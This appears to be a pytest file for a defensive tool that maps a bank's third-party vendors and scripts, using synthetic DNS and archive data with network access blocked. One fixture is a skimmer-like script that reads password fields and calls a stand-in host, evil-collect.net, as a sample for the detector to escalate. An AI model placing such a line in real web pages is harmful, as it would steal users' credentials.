"""Phase 3 tests: synthetic archives, fake DNS/RIPEstat, no network."""
import hashlib
import itertools
import json
import random
import socket

import pytest

from core.evidence_store import add_evidence, cache_payload
from core.identity import identify_asset
from core.local_ai import load_local_ai
from core.policy_guard import get_guard, start_scan
from db import open_db
from phase3 import run_phase3
from phase3.extract import csp_covers
from phase3.model import vendor_domain
from phase3.risk import Cascade, Edge


@pytest.fixture(autouse=True)
def no_network(monkeypatch):
    def refuse(*a, **k):
        raise AssertionError("network access attempted")
    monkeypatch.setattr(socket.socket, "connect", refuse)
    monkeypatch.setattr(socket, "getaddrinfo", refuse)


DNS = {
    ("au.bank.in", "TXT"): ["v=spf1 include:spf.protection.outlook.com -all", "google-site-verification=abc"],
    ("spf.protection.outlook.com", "TXT"): ["v=spf1 include:spf.sendgrid.net -all"],
    ("au.bank.in", "MX"): ["au-bank-in.mail.protection.outlook.com"],
    ("au.bank.in", "NS"): ["ns-1.awsdns-01.com", "a.ns.cloudflare.com"],
    ("netbanking.au.bank.in", "CNAME"): ["x.edgekey.net"],
    ("x.edgekey.net", "A"): ["203.0.113.10"],
    ("pay.au.bank.in", "A"): ["203.0.113.11"],
    ("old.au.bank.in", "CNAME"): ["gone.azurewebsites.net"],
    ("checkout.razorpay.com", "A"): ["203.0.113.20"],
    ("cdn.hyperverge.co", "A"): ["203.0.113.21"],
}


def resolver(name, rtype):
    if name == "gone.azurewebsites.net":
        return "nxdomain", []
    values = DNS.get((name, rtype))
    return ("ok", values) if values else ("nodata", [])


def ripestat(endpoint, resource):
    return {"asns": ["16509"]} if endpoint == "network-info" else {"holder": "AMAZON-02 - Amazon.com, Inc."}


SCRIPT_V1 = b"window.pay=function(){};"
SCRIPT_V2 = b"document.querySelector('input[type=password]');fetch('https://evil-collect.net/c')"


def _req(url, rtype="Script", doc="https://pay.au.bank.in/", sha=None, initiator=None, method="GET", headers=None):
    return {"request": {"request": {"url": url, "method": method}, "documentURL": doc, "type": rtype,
                        "frameId": "main", "initiator": {"url": initiator} if initiator else {}},
            "response": {"hash": sha, "response": {"status": 200, "headers": headers or {}}}}


def _result(uuid, when, body, extra=(), host="pay.au.bank.in"):
    page = f"https://{host}/"
    js = "https://checkout.razorpay.com/v1/checkout.js"
    return {"task": {"url": page, "uuid": uuid, "time": when}, "data": {"requests": [
        _req(page, "Document", page, headers={"Content-Security-Policy": "script-src 'self' *.razorpay.com"}),
        _req(js + "?cb=" + uuid, doc=page, sha=hashlib.sha256(body).hexdigest()),
        *extra]}}


def seed(conn, tmp_path, scan_id, result, body, hosts=("au.bank.in", "netbanking.au.bank.in", "pay.au.bank.in", "old.au.bank.in")):
    for host in hosts:
        ident = identify_asset("au_bank_real", "fqdn", host)
        conn.execute("INSERT OR IGNORE INTO assets VALUES (?,?,?,?,?,?,?,?,?)",
                     (ident.asset_id, ident.scope_id, "fqdn", host, ident.apex_domain, "CONFIRMED_OWNED", "prod",
                      "2026-12-01T00:00:00Z", "2026-12-01T00:00:00Z"))
        add_evidence(conn, scan_id=scan_id, source_name="certspotter", source_group="ct_logs",
                     raw_payload={"h": host}, excerpt={"host": host}, asset_id=ident.asset_id, cache_dir=tmp_path)
    cache_payload(tmp_path, body)
    add_evidence(conn, scan_id=scan_id, source_name="urlscan", source_group="urlscan_render", raw_payload=result,
                 excerpt={"uuid": result["task"]["uuid"]}, source_url="https://urlscan.io/api/v1/result/x/",
                 source_observed_at=result["task"]["time"], cache_dir=tmp_path)


def run(conn, tmp_path, scan_id, **kw):
    return run_phase3(conn, scan_id, cache_dir=tmp_path, ai=load_local_ai("mock"), resolver=kw.pop("resolver", resolver),
                      ripestat=kw.pop("ripestat", ripestat), **kw)


@pytest.fixture
def world(tmp_path):
    conn = open_db(":memory:")
    start_scan(conn, "s1", "au_bank_real")
    seed(conn, tmp_path, "s1", _result("aaaa", "2026-12-01T00:00:00Z", SCRIPT_V1), SCRIPT_V1)
    return conn, tmp_path, run(conn, tmp_path, "s1")


def rows(conn, sql, *args):
    return [dict(r) for r in conn.execute(sql, args)]


def test_every_vendor_is_anchored_and_cited(world):
    conn, _, report = world
    vendors = rows(conn, "SELECT * FROM vendors")
    domains = {v["vendor_domain"] for v in vendors}
    assert {"razorpay.com", "akamai.net", "outlook.com", "sendgrid.net", "amazonaws.com", "cloudflare.com"} <= domains
    for v in vendors:
        assert json.loads(v["hop_chain_json"])[0].endswith("au.bank.in")
    assert rows(conn, "SELECT * FROM v_ungrounded_citations") == []
    assert "google.com" in report.txt_account_hints and "google.com" not in domains


def test_third_party_page_cannot_anchor(tmp_path):
    conn = open_db(":memory:")
    start_scan(conn, "s1", "au_bank_real")
    seed(conn, tmp_path, "s1", _result("bbbb", "2026-12-01T00:00:00Z", SCRIPT_V1, host="news.example.org"), SCRIPT_V1,
         hosts=())
    report = run(conn, tmp_path, "s1")
    assert report.skipped["not_bank_origin"] == 1
    assert rows(conn, "SELECT * FROM vendors") == []


def test_dangling_cname_needs_nxdomain(world, tmp_path):
    conn, _, _ = world
    found = rows(conn, "SELECT * FROM misconfigurations")
    assert [m["rule_id"] for m in found] == ["dangling_cname_takeover"]

    def timeout(name, rtype):
        return ("error", []) if name == "gone.azurewebsites.net" else resolver(name, rtype)

    run(conn, tmp_path, "s1", resolver=timeout)
    assert rows(conn, "SELECT * FROM misconfigurations") == []      # a timeout is not evidence of takeover


def test_nameserver_redundancy(world):
    conn, _, _ = world
    netbanking = rows(conn, "SELECT metadata_json FROM graph_nodes WHERE label='netbanking.au.bank.in'")[0]
    assert len(json.loads(netbanking["metadata_json"])["redundancy_groups"]["dns:au.bank.in"]) == 2


def test_split_modes_and_concentration(world):
    conn, _, report = world
    modes = {(r["edge_kind"], r["propagation_mode"]) for r in rows(conn, "SELECT * FROM graph_edges")}
    assert ("script_execution", "compromise") in modes and ("dns", "outage") in modes
    aws = [c for c in report.concentration if c["provider"] == "amazonaws.com"]
    assert aws and {"NetBanking", "Payments_UPI"} <= set(aws[0]["journeys"])
    assert report.loss["compromise"] > 0 and report.chokepoints
    assert all(c["leverage"] > 0 for c in report.chokepoints)


def test_drift_monitor_then_escalate(world):
    conn, tmp_path, _ = world
    assert rows(conn, "SELECT h_script_verdict FROM script_inventory")[0]["h_script_verdict"] == "MONITOR"
    quiet = SCRIPT_V1 + b"//v1.1"
    start_scan(conn, "s2", "au_bank_real")
    seed(conn, tmp_path, "s2", _result("cccc", "2026-12-08T00:00:00Z", quiet), quiet)
    run(conn, tmp_path, "s2")
    row = rows(conn, "SELECT * FROM script_inventory WHERE scan_id='s2'")[0]
    assert (row["hash_changed"], row["h_script_verdict"], row["behavior_risk_signal"]) == (1, "MONITOR", "none")
    start_scan(conn, "s3", "au_bank_real")
    extra = [_req("https://evil-collect.net/c", "Fetch", method="POST",
                  initiator="https://checkout.razorpay.com/v1/checkout.js?cb=dddd")]
    seed(conn, tmp_path, "s3", _result("dddd", "2026-12-15T00:00:00Z", SCRIPT_V2, extra), SCRIPT_V2)
    run(conn, tmp_path, "s3")
    row = rows(conn, "SELECT * FROM script_inventory WHERE scan_id='s3'")[0]
    assert (row["h_script_verdict"], row["behavior_risk_signal"]) == ("ESCALATE", "new_external_domain")
    assert row["csp_covered"] == 1 and row["has_sri"] is None          # no DOM archived: SRI unknown, not "absent"
    assert rows(conn, "SELECT tier FROM vendors WHERE scan_id='s3' AND vendor_domain='evil-collect.net'")[0]["tier"] == 4


def test_rerun_is_idempotent(world):
    conn, tmp_path, first = world
    before = {t: len(rows(conn, f"SELECT * FROM {t}")) for t in ("vendors", "graph_edges", "chokepoint_rankings")}
    second = run(conn, tmp_path, "s1")
    assert before == {t: len(rows(conn, f"SELECT * FROM {t}")) for t in before}
    assert second.loss == first.loss


def test_lookups_are_audited_and_replay_stays_offline(world):
    conn, tmp_path, live = world
    audit = rows(conn, "SELECT DISTINCT action_type, decision FROM policy_audit_log")
    assert {a["action_type"] for a in audit} <= {"passive_query", "offline_scan"}
    start_scan(conn, "r1", "au_bank_real", replay_mode=True)

    def forbidden(*a):
        raise AssertionError("live lookup in replay mode")

    report = run(conn, tmp_path, "r1", input_scan_ids=["s1"], resolver=forbidden, ripestat=forbidden)
    assert report.loss == pytest.approx(live.loss, abs=0.01)
    assert report.counts["vendor_domains"] == live.counts["vendor_domains"]


def test_vendor_domain_handles_bank_in():
    assert vendor_domain("x.au.bank.in") == "au.bank.in"
    assert vendor_domain("ns-1.awsdns-01.co.uk") == "amazonaws.com"


def test_csp_coverage():
    url = "https://cdn.vendor.com/a.js"
    hdr = lambda v: {"content-security-policy": v}
    assert csp_covers(hdr("script-src *"), url, "a.au.bank.in", None) == 0
    assert csp_covers(hdr("default-src 'self'"), url, "a.au.bank.in", None) == 0
    assert csp_covers(hdr("default-src 'self'"), url, "cdn.vendor.com", None) == 1
    assert csp_covers(hdr("script-src *.vendor.com"), url, "a.au.bank.in", None) == 1
    assert csp_covers({"content-security-policy-report-only": "script-src 'self'"}, url, "h", None) == 0
    assert csp_covers(None, url, "h", None) is None


def _brute(edges, seeds, journeys):
    variables = [("e", e.id, e.p) for e in edges] + [("s", n, s["outage"]) for n, s in seeds.items()]
    totals = dict.fromkeys(journeys, 0.0)
    for bits in itertools.product([0, 1], repeat=len(variables)):
        weight, on = 1.0, {}
        for bit, (kind, key, p) in zip(bits, variables):
            weight *= p if bit else 1 - p
            on[kind, key] = bit
        failed = {n for (k, n), b in on.items() if k == "s" and b}
        for _ in range(12):
            for node in {e.src for e in edges}:
                out = [e for e in edges if e.src == node]
                plain = any(on["e", e.id] and e.dst in failed for e in out if not e.redundancy)
                group = [e for e in out if e.redundancy]
                red = any(on["e", e.id] for e in group) and all(not on["e", e.id] or e.dst in failed for e in group)
                if plain or red:
                    failed.add(node)
        for j in journeys:
            totals[j] += weight * (j in failed)
    return totals


@pytest.mark.parametrize("trial", range(12))
def test_engine_matches_brute_force(trial):
    rng = random.Random(trial)
    names = ["J1", "J2", "a", "b", "c", "d"]
    edges = []
    for i in range(7):                                  # random digraph, cycles allowed
        src, dst = rng.sample(names, 2)
        edges.append(Edge(f"x{i}", src, dst, round(rng.uniform(.1, .9), 2), frozenset({"outage"})))
    edges += [Edge("r1", "a", "c", .9, frozenset({"outage"}), "g"), Edge("r2", "a", "d", .8, frozenset({"outage"}), "g")]
    seeds = {n: {"outage": round(rng.uniform(.05, .5), 2)} for n in ["b", "c", "d"]}
    journeys = {"J1": 1.0, "J2": .5}
    reachable = Cascade(edges, seeds, journeys).graph("outage")
    kept = [d["edge"] for *_, d in reachable.edges(data=True)]
    truth = _brute(kept, {n: s for n, s in seeds.items() if n in reachable}, journeys)
    exact = Cascade(edges, seeds, journeys, exact_limit=20).journey_probabilities("outage")
    sampled = Cascade(edges, seeds, journeys, exact_limit=0, samples=200_000).journey_probabilities("outage")
    assert exact == pytest.approx(truth, abs=1e-9)
    assert sampled == pytest.approx(truth, abs=0.006)


def test_redundant_provider_is_not_a_single_point(world):
    _, _, report = world
    by_name = {c["provider"]: c for c in report.concentration if c["mode"] == "outage"}
    assert by_name["cloudflare.com"]["single_point_for"] == []       # second DNS provider covers it
    assert "NetBanking" in by_name["amazonaws.com"]["single_point_for"]   # hosts the CDN edge


def test_cve_shadow_asset_dom_and_sri(tmp_path):
    conn = open_db(":memory:")
    start_scan(conn, "s1", "au_bank_real")
    body = SCRIPT_V1
    result = _result("eeee", "2026-12-01T00:00:00Z", body)
    seed(conn, tmp_path, "s1", result, body)
    html = ('<script src="https://checkout.razorpay.com/v1/checkout.js?cb=eeee" integrity="sha384-x"></script>'
            '<form action="https://secure.billdesk.com/pgi" method="post"></form>'
            '<iframe src="https://cdn.hyperverge.co/kyc"></iframe>')
    add_evidence(conn, scan_id="s1", source_name="urlscan", source_group="urlscan_render", raw_payload=html,
                 excerpt={"dom": "eeee"}, source_url="https://urlscan.io/dom/eeee/", cache_dir=tmp_path)
    conn.execute("UPDATE assets SET ownership_status='SHADOW_CANDIDATE' WHERE canonical_key='netbanking.au.bank.in'")
    nb = identify_asset("au_bank_real", "fqdn", "netbanking.au.bank.in").asset_id
    ev = conn.execute("SELECT evidence_id FROM evidence WHERE asset_id=?", (nb,)).fetchone()[0]
    conn.execute("INSERT INTO technologies VALUES ('t1','s1',?,'nginx',NULL,NULL,'1.0',NULL,'header',0.9,?)",
                 (nb, json.dumps([ev])))
    conn.execute("INSERT INTO vulnerabilities VALUES ('v1','s1',?,'t1','CVE-2099-0001',NULL,9.8,0.4,1,NULL,NULL,"
                 "'CONFIRMED_AFFECTED',0.95,0.9,0.97,0.0,?)", (nb, json.dumps([ev])))
    conn.commit()
    report = run(conn, tmp_path, "s1")
    kinds = {c["intervention"] for c in report.chokepoints}
    assert {"patch_cve", "remove_shadow_asset", "provider_failover"} <= kinds
    assert rows(conn, "SELECT has_sri, csp_covered FROM script_inventory")[0] == {"has_sri": 1, "csp_covered": 1}
    anchors = {(r["vendor_domain"], r["anchor_type"]) for r in rows(conn, "SELECT * FROM vendors")}
    assert {("billdesk.com", "form_action"), ("hyperverge.co", "iframe_src")} <= anchors
    assert not any("checkout.js" in c["target"] for c in report.chokepoints)   # already SRI + CSP locked


def test_local_llm_classifies_unknowns_and_cannot_invent_numbers(world):
    import re

    from core.local_ai import MockLLM
    conn, tmp_path, _ = world
    start_scan(conn, "s9", "au_bank_real")
    seed(conn, tmp_path, "s9", _result("ffff", "2026-12-09T00:00:00Z", SCRIPT_V1,
                                        [_req("https://api.unknownvendor.io/x", "Fetch")]), SCRIPT_V1)

    def answer(messages, schema):
        cited = re.findall(r"ev_[0-9a-f]{24}", messages[1]["content"])
        props = schema["properties"]
        if "category" in props:
            return {"category": "kyc", "evidence_ids": cited[:1]}
        if "journeys" in props:
            return {"journeys": [], "evidence_ids": cited[:1]}
        return {"summary": "Risk is 99.9 percent.", "cited_evidence_ids": cited[:1]}

    ai = load_local_ai("mock")
    ai.llm = MockLLM(handler=answer)
    ai.llm.name = "scripted-llm"
    report = run_phase3(conn, "s9", cache_dir=tmp_path, ai=ai, resolver=resolver, ripestat=ripestat)
    assert rows(conn, "SELECT category FROM vendors WHERE scan_id='s9' AND vendor_domain='unknownvendor.io'")[0]["category"] == "kyc"
    assert "99.9" not in report.brief
